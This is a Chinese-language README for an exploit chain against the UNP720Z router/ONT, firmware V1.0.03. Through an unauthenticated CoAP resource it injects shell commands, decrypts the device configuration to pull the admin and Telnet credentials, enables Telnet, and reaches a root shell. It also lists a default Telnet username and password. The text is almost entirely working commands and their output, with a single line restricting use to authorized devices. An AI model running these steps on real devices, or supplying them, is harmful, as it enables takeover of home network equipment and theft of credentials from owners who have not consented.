# UNP720Z 未授权 CoAP 命令注入与 Telnet 启用

已验证设备：`UNP720Z`，固件 `V1.0.03`。只应在自己拥有或获明确授权的设备上使用。

## 1. CoAP 未授权命令注入

设备监听 `UDP 5683`。`/.well-known/core` 暴露 `/qlink/wlantest` 资源；该资源接受 `LinuxOrder` 字段并直接作为 shell 命令执行。

先确认资源：

```bash
ONT_HOST=192.168.1.1 python3 coapcli.py get .well-known/core
```

执行命令：

```bash
ONT_HOST=192.168.1.1 python3 inject.py /bin/busybox id
```

返回：

```text
uid=107(java) gid=110(csp)
```

## 2. 解密设备配置

```bash
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml'
```

明文配置写入：

```text
/tmp/debug-decry-cfg
```

查看 Web 管理员账号：

```bash
ONT_HOST=192.168.1.1 python3 inject.py "/bin/busybox sed -n '/<Tbl name=\"DevAuthInfo\"/,/<\\/Tbl>/p' /tmp/debug-decry-cfg"
```

查看 Telnet 配置及账号表：

```bash
ONT_HOST=192.168.1.1 python3 inject.py "/bin/busybox sed -n '/<Tbl name=\"TelnetCfg\"/,/<\\/Tbl>/p' /tmp/debug-decry-cfg"
ONT_HOST=192.168.1.1 python3 inject.py "/bin/busybox sed -n '/<Tbl name=\"TelnetUser\"/,/<\\/Tbl>/p' /tmp/debug-decry-cfg"
```

`DevAuthInfo` 的 `Level=1` 为 Web 管理员账号；`TelnetUser` 中 `Type=LAN` 为 Telnet 登录账号。

## 3. 开启 Telnet

LAN 侧长期开启，WAN 侧保持关闭：

```bash
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB set TelnetCfg 0 TS_Enable 1'
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB set TelnetCfg 0 Lan_Enable 1'
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB set TelnetCfg 0 Wan_Enable 0'
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB set TelnetCfg 0 Lan_EnableAfterOlt 1'
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB set TelnetCfg 0 TS_Sprtwl_Mode 1'
ONT_HOST=192.168.1.1 python3 inject.py '/bin/sidbg 1 DB save'
```

确认 23 端口：

```bash
nmap -n -sT -p23 192.168.1.1
```

## 4. 登录 Telnet

账号来自 `TelnetUser` 表中 `Type=LAN` 的那一行：

```bash
telnet 192.168.1.1
```

登录后返回 root shell：

```text
/ # id
uid=0(root) gid=0(root)
```

设备默认的 Telnet 账号密码可尝试 `CMCCAdmin` / `aDm8H%MdA`；如果设备修改过，则使用 `TelnetUser` 表中对应的值。

## 5. 通过 Telnet 修改配置

```bash
sidbg 1 DB decry /userconfig/cfg/db_user_cfg.xml
cat /tmp/debug-decry-cfg
sidbg 1 DB set TelnetCfg 0 Lan_Enable 1
sidbg 1 DB save
```

## 文件

- `coapcli.py`：标准库 CoAP 客户端
- `inject.py`：通过 `/qlink/wlantest` 的 `LinuxOrder` 执行命令
